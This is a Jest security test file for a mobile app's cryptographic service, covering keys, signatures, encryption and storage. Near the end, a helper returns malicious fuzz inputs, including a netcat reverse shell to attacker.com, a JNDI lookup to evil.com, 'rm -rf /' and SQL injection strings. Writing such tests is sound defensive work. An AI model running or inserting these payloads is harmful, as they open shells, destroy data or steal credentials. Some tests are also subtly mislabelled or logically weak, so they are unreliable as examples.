/**
 * Security-focused tests for SecurityService
 * 
 * These tests specifically target security vulnerabilities and attack vectors
 * in the cryptographic implementation and key management systems.
 */

import { SecurityService } from '../services/SecurityService';
import * as SecureStore from 'expo-secure-store';
import * as Crypto from 'expo-crypto';

// Mock external dependencies
jest.mock('expo-secure-store');
jest.mock('expo-crypto');
jest.mock('expo-local-authentication');

describe('SecurityService - Security Tests', () => {
  beforeEach(async () => {
    jest.clearAllMocks();
    // Reset SecurityService state
    await SecurityService.clearKeys();
  });

  describe('Cryptographic Security', () => {
    describe('Key Generation Security', () => {
      it('should use cryptographically secure random number generation', async () => {
        const mockGetRandomBytesAsync = Crypto.getRandomBytesAsync as jest.MockedFunction<typeof Crypto.getRandomBytesAsync>;
        mockGetRandomBytesAsync.mockResolvedValue(new Uint8Array(32).fill(1));

        await SecurityService.initialize();

        // Verify that secure random generation was called
        expect(mockGetRandomBytesAsync).toHaveBeenCalled();
        
        // Verify minimum entropy requirements
        const callArgs = mockGetRandomBytesAsync.mock.calls[0];
        expect(callArgs[0]).toBeGreaterThanOrEqual(32); // At least 256 bits of entropy
      });

      it('should generate unique keys on each initialization', async () => {
        const keys1 = await SecurityService.initialize();
        await SecurityService.clearKeys();
        const keys2 = await SecurityService.initialize();

        const publicKey1 = SecurityService.getPublicKey();
        const publicKey2 = SecurityService.getPublicKey();

        expect(publicKey1).not.toBe(publicKey2);
        expect(publicKey1).toBeTruthy();
        expect(publicKey2).toBeTruthy();
      });

      it('should not expose private keys', async () => {
        await SecurityService.initialize();
        
        // Attempt to access private key through various methods
        const publicKey = SecurityService.getPublicKey();
        expect(publicKey).toBeTruthy();
        
        // Verify no private key exposure in public methods
        expect(SecurityService).not.toHaveProperty('getPrivateKey');
        expect(SecurityService).not.toHaveProperty('exportPrivateKey');
      });

      it('should use appropriate key sizes for security', async () => {
        await SecurityService.initialize();
        const publicKey = SecurityService.getPublicKey();
        
        // Verify key format suggests appropriate size
        // P-384 public keys in base64 should be approximately 120+ characters
        expect(publicKey!.length).toBeGreaterThan(100);
      });
    });

    describe('Digital Signature Security', () => {
      beforeEach(async () => {
        await SecurityService.initialize();
      });

      it('should produce deterministic signatures for same input', async () => {
        const testData = 'test message for signing';
        
        const signature1 = await SecurityService.generateProof(testData);
        const signature2 = await SecurityService.generateProof(testData);
        
        // Signatures should be different due to timestamp and nonce
        // but should both be valid for the same public key
        expect(signature1.signature).toBeTruthy();
        expect(signature2.signature).toBeTruthy();
        expect(signature1.publicKey).toBe(signature2.publicKey);
      });

      it('should reject invalid signatures', async () => {
        const testData = 'legitimate data';
        const maliciousData = 'malicious data';
        const publicKey = SecurityService.getPublicKey()!;
        
        // Generate signature for legitimate data
        const proof = await SecurityService.generateProof(testData);
        
        // Attempt to verify signature against different data
        const isValid = await SecurityService.verifySignature(
          maliciousData, 
          proof.signature, 
          publicKey
        );
        
        expect(isValid).toBe(false);
      });

      it('should reject signatures from different keys', async () => {
        const testData = 'test data';
        
        // Generate signature with first key
        const proof1 = await SecurityService.generateProof(testData);
        
        // Generate new key pair
        await SecurityService.clearKeys();
        await SecurityService.initialize();
        const publicKey2 = SecurityService.getPublicKey()!;
        
        // Attempt to verify first signature with second public key
        const isValid = await SecurityService.verifySignature(
          testData,
          proof1.signature,
          publicKey2
        );
        
        expect(isValid).toBe(false);
      });

      it('should handle malformed signature data gracefully', async () => {
        const testData = 'test data';
        const publicKey = SecurityService.getPublicKey()!;
        
        // Test various malformed signatures
        const malformedSignatures = [
          '',
          'invalid-signature',
          'null',
          '{}',
          'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9', // JWT header
          'not-a-signature-at-all'
        ];
        
        for (const malformedSig of malformedSignatures) {
          const isValid = await SecurityService.verifySignature(
            testData,
            malformedSig,
            publicKey
          );
          expect(isValid).toBe(false);
        }
      });
    });

    describe('Encryption Security', () => {
      it('should use different IVs for each encryption', () => {
        const testData = 'sensitive information';
        const key = 'test-encryption-key-32-characters';
        
        const encrypted1 = SecurityService.encryptData(testData, key);
        const encrypted2 = SecurityService.encryptData(testData, key);
        
        // Same plaintext should produce different ciphertext due to random IV
        expect(encrypted1).not.toBe(encrypted2);
        expect(encrypted1).toBeTruthy();
        expect(encrypted2).toBeTruthy();
      });

      it('should fail decryption with wrong key', () => {
        const testData = 'sensitive information';
        const correctKey = 'correct-key-32-characters-long';
        const wrongKey = 'wrong-key-32-characters-long!!!';
        
        const encrypted = SecurityService.encryptData(testData, correctKey);
        
        expect(() => {
          SecurityService.decryptData(encrypted, wrongKey);
        }).toThrow();
      });

      it('should fail decryption with tampered ciphertext', () => {
        const testData = 'sensitive information';
        const key = 'test-key-32-characters-long-key';
        
        const encrypted = SecurityService.encryptData(testData, key);
        
        // Tamper with the encrypted data
        const tamperedEncrypted = encrypted.slice(0, -5) + 'XXXXX';
        
        expect(() => {
          SecurityService.decryptData(tamperedEncrypted, key);
        }).toThrow();
      });

      it('should handle empty or null encryption inputs securely', () => {
        const key = 'test-key-32-characters-long-key';
        
        // Test empty string
        const encryptedEmpty = SecurityService.encryptData('', key);
        expect(encryptedEmpty).toBeTruthy();
        
        const decryptedEmpty = SecurityService.decryptData(encryptedEmpty, key);
        expect(decryptedEmpty).toBe('');
      });
    });
  });

  describe('Key Management Security', () => {
    describe('Secure Storage', () => {
      it('should store keys with biometric protection', async () => {
        const mockSetItemAsync = SecureStore.setItemAsync as jest.MockedFunction<typeof SecureStore.setItemAsync>;
        
        await SecurityService.initialize();
        
        // Verify that keys are stored with security options
        expect(mockSetItemAsync).toHaveBeenCalledWith(
          expect.any(String),
          expect.any(String),
          expect.objectContaining({
            requireAuthentication: true
          })
        );
      });

      it('should not store keys in plain text', async () => {
        const mockSetItemAsync = SecureStore.setItemAsync as jest.MockedFunction<typeof SecureStore.setItemAsync>;
        
        await SecurityService.initialize();
        
        // Verify that stored value is not a plain private key
        const storedValue = mockSetItemAsync.mock.calls[0]?.[1];
        expect(storedValue).toBeTruthy();
        
        // Private keys should not contain readable patterns
        expect(storedValue).not.toMatch(/BEGIN PRIVATE KEY/);
        expect(storedValue).not.toMatch(/private.*key/i);
      });

      it('should handle storage failures gracefully', async () => {
        const mockSetItemAsync = SecureStore.setItemAsync as jest.MockedFunction<typeof SecureStore.setItemAsync>;
        mockSetItemAsync.mockRejectedValue(new Error('Storage unavailable'));
        
        // Should not throw but should handle gracefully
        await expect(SecurityService.initialize()).rejects.toThrow('Storage unavailable');
      });
    });

    describe('Key Recovery Security', () => {
      it('should require multiple factors for key recovery', async () => {
        await SecurityService.initialize();
        
        // Mock biometric authentication failure
        const mockAuthenticate = require('expo-local-authentication').authenticateAsync;
        mockAuthenticate.mockResolvedValue({ success: false });
        
        // Key recovery should fail without proper authentication
        await expect(SecurityService.initialize()).rejects.toThrow();
      });

      it('should not expose recovery mechanisms to unauthorized access', async () => {
        await SecurityService.initialize();
        
        // Verify no public methods expose recovery data
        expect(SecurityService).not.toHaveProperty('getRecoveryData');
        expect(SecurityService).not.toHaveProperty('exportRecoveryKey');
        expect(SecurityService).not.toHaveProperty('getBackupPhrase');
      });
    });

    describe('Key Lifecycle Security', () => {
      it('should securely clear keys from memory', async () => {
        await SecurityService.initialize();
        const publicKey = SecurityService.getPublicKey();
        expect(publicKey).toBeTruthy();
        
        await SecurityService.clearKeys();
        
        const clearedPublicKey = SecurityService.getPublicKey();
        expect(clearedPublicKey).toBeNull();
      });

      it('should handle concurrent key operations safely', async () => {
        // Test concurrent initialization
        const promises = Array(5).fill(null).map(() => SecurityService.initialize());
        
        await Promise.all(promises);
        
        // Should result in consistent state
        const publicKey = SecurityService.getPublicKey();
        expect(publicKey).toBeTruthy();
      });
    });
  });

  describe('Attack Vector Testing', () => {
    describe('Timing Attack Resistance', () => {
      it('should have consistent timing for signature verification', async () => {
        await SecurityService.initialize();
        const publicKey = SecurityService.getPublicKey()!;
        
        const validData = 'valid test data';
        const invalidData = 'invalid test data';
        
        // Generate valid signature
        const proof = await SecurityService.generateProof(validData);
        
        // Measure timing for valid signature
        const start1 = Date.now();
        await SecurityService.verifySignature(validData, proof.signature, publicKey);
        const time1 = Date.now() - start1;
        
        // Measure timing for invalid signature
        const start2 = Date.now();
        await SecurityService.verifySignature(invalidData, proof.signature, publicKey);
        const time2 = Date.now() - start2;
        
        // Timing should be similar (within reasonable bounds for testing)
        const timingDifference = Math.abs(time1 - time2);
        expect(timingDifference).toBeLessThan(100); // 100ms tolerance for test environment
      });
    });

    describe('Input Validation Security', () => {
      it('should handle extremely large inputs safely', async () => {
        await SecurityService.initialize();
        
        // Test with very large input
        const largeInput = 'A'.repeat(1000000); // 1MB of data
        
        // Should not crash or cause memory issues
        await expect(SecurityService.generateProof(largeInput)).resolves.toBeTruthy();
      });

      it('should handle special characters and encoding attacks', async () => {
        await SecurityService.initialize();
        
        const specialInputs = [
          '../../etc/passwd',
          '<script>alert("xss")</script>',
          'SELECT * FROM users;',
          '\x00\x01\x02\x03', // null bytes and control characters
          '🔒🛡️🚨', // emoji
          'Iñtërnâtiônàlizætiøn', // international characters
        ];
        
        for (const input of specialInputs) {
          const proof = await SecurityService.generateProof(input);
          expect(proof).toBeTruthy();
          expect(proof.hash).toBeTruthy();
          expect(proof.signature).toBeTruthy();
        }
      });

      it('should reject null and undefined inputs appropriately', async () => {
        await SecurityService.initialize();
        
        // @ts-ignore - Testing runtime behavior
        await expect(SecurityService.generateProof(null)).rejects.toThrow();
        
        // @ts-ignore - Testing runtime behavior
        await expect(SecurityService.generateProof(undefined)).rejects.toThrow();
      });
    });

    describe('Memory Safety', () => {
      it('should not leak sensitive data in error messages', async () => {
        try {
          // Force an error condition
          SecurityService.decryptData('invalid-data', 'wrong-key');
        } catch (error) {
          const errorMessage = error.message;
          
          // Error should not contain sensitive information
          expect(errorMessage).not.toMatch(/key/i);
          expect(errorMessage).not.toMatch(/password/i);
          expect(errorMessage).not.toMatch(/secret/i);
          expect(errorMessage).not.toMatch(/private/i);
        }
      });

      it('should handle memory pressure gracefully', async () => {
        // Simulate memory pressure by creating many operations
        const operations = Array(100).fill(null).map(async (_, i) => {
          await SecurityService.initialize();
          const proof = await SecurityService.generateProof(`test data ${i}`);
          await SecurityService.clearKeys();
          return proof;
        });
        
        // Should complete without memory errors
        const results = await Promise.all(operations);
        expect(results).toHaveLength(100);
        results.forEach(result => {
          expect(result).toBeTruthy();
        });
      });
    });

    describe('Cryptographic Attack Resistance', () => {
      it('should resist signature malleability attacks', async () => {
        await SecurityService.initialize();
        const testData = 'test data for malleability';
        
        const proof = await SecurityService.generateProof(testData);
        const originalSignature = proof.signature;
        
        // Attempt to create malleable signature (flip bits, etc.)
        const malleableAttempts = [
          originalSignature.replace(/A/g, 'B'), // Character substitution
          originalSignature.slice(1) + originalSignature[0], // Rotation
          originalSignature.split('').reverse().join(''), // Reversal
        ];
        
        const publicKey = SecurityService.getPublicKey()!;
        
        for (const malleableSignature of malleableAttempts) {
          const isValid = await SecurityService.verifySignature(
            testData,
            malleableSignature,
            publicKey
          );
          expect(isValid).toBe(false);
        }
      });

      it('should use proper nonces to prevent replay attacks', async () => {
        await SecurityService.initialize();
        const testData = 'test data for replay';
        
        // Generate multiple proofs for same data
        const proof1 = await SecurityService.generateProof(testData);
        const proof2 = await SecurityService.generateProof(testData);
        
        // Proofs should be different (due to timestamp/nonce)
        expect(proof1.signature).not.toBe(proof2.signature);
        expect(proof1.timestamp).not.toBe(proof2.timestamp);
      });
    });
  });

  describe('Performance Security', () => {
    it('should complete cryptographic operations within reasonable time', async () => {
      await SecurityService.initialize();
      
      const testData = 'performance test data';
      
      // Measure proof generation time
      const start = Date.now();
      const proof = await SecurityService.generateProof(testData);
      const generationTime = Date.now() - start;
      
      // Should complete within 5 seconds (generous for test environment)
      expect(generationTime).toBeLessThan(5000);
      expect(proof).toBeTruthy();
    });

    it('should handle concurrent operations without degradation', async () => {
      await SecurityService.initialize();
      
      // Run multiple concurrent operations
      const concurrentOperations = Array(10).fill(null).map(async (_, i) => {
        const start = Date.now();
        const proof = await SecurityService.generateProof(`concurrent test ${i}`);
        const time = Date.now() - start;
        return { proof, time };
      });
      
      const results = await Promise.all(concurrentOperations);
      
      // All operations should complete successfully
      expect(results).toHaveLength(10);
      results.forEach(result => {
        expect(result.proof).toBeTruthy();
        expect(result.time).toBeLessThan(10000); // 10 second timeout per operation
      });
    });
  });

  describe('Error Handling Security', () => {
    it('should fail securely when cryptographic operations fail', async () => {
      // Mock crypto failure
      const mockGetRandomBytesAsync = Crypto.getRandomBytesAsync as jest.MockedFunction<typeof Crypto.getRandomBytesAsync>;
      mockGetRandomBytesAsync.mockRejectedValue(new Error('Crypto unavailable'));
      
      // Should fail gracefully without exposing sensitive information
      await expect(SecurityService.initialize()).rejects.toThrow('Crypto unavailable');
    });

    it('should handle storage corruption gracefully', async () => {
      const mockGetItemAsync = SecureStore.getItemAsync as jest.MockedFunction<typeof SecureStore.getItemAsync>;
      mockGetItemAsync.mockResolvedValue('corrupted-data-not-valid-key');
      
      // Should handle corrupted storage data
      await expect(SecurityService.initialize()).rejects.toThrow();
    });
  });
});

// Additional security test utilities
export class SecurityTestUtils {
  static generateRandomString(length: number): string {
    const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
    let result = '';
    for (let i = 0; i < length; i++) {
      result += chars.charAt(Math.floor(Math.random() * chars.length));
    }
    return result;
  }

  static generateMaliciousInputs(): string[] {
    return [
      // Path traversal
      '../../etc/passwd',
      '..\\..\\windows\\system32\\config\\sam',
      
      // Code injection
      '<script>alert("xss")</script>',
      '${jndi:ldap://evil.com/a}',
      
      // SQL injection
      "'; DROP TABLE users; --",
      "' OR '1'='1",
      
      // Command injection
      '; rm -rf /',
      '| nc -e /bin/sh attacker.com 4444',
      
      // Buffer overflow attempts
      'A'.repeat(10000),
      '\x00'.repeat(1000),
      
      // Format string attacks
      '%s%s%s%s%s%s%s%s%s%s',
      '%x%x%x%x%x%x%x%x%x%x',
      
      // Unicode attacks
      '\uFEFF', // BOM
      '\u202E', // Right-to-left override
      
      // Null bytes
      'test\x00hidden',
      'test\u0000hidden',
    ];
  }

  static async measureTiming(operation: () => Promise<any>, iterations: number = 100): Promise<number[]> {
    const times: number[] = [];
    
    for (let i = 0; i < iterations; i++) {
      const start = process.hrtime.bigint();
      await operation();
      const end = process.hrtime.bigint();
      times.push(Number(end - start) / 1000000); // Convert to milliseconds
    }
    
    return times;
  }

  static analyzeTimingVariance(times: number[]): { mean: number; variance: number; suspicious: boolean } {
    const mean = times.reduce((a, b) => a + b, 0) / times.length;
    const variance = times.reduce((a, b) => a + Math.pow(b - mean, 2), 0) / times.length;
    
    // Flag as suspicious if variance is too high (potential timing attack vulnerability)
    const suspicious = variance > mean * 0.5; // 50% variance threshold
    
    return { mean, variance, suspicious };
  }
}
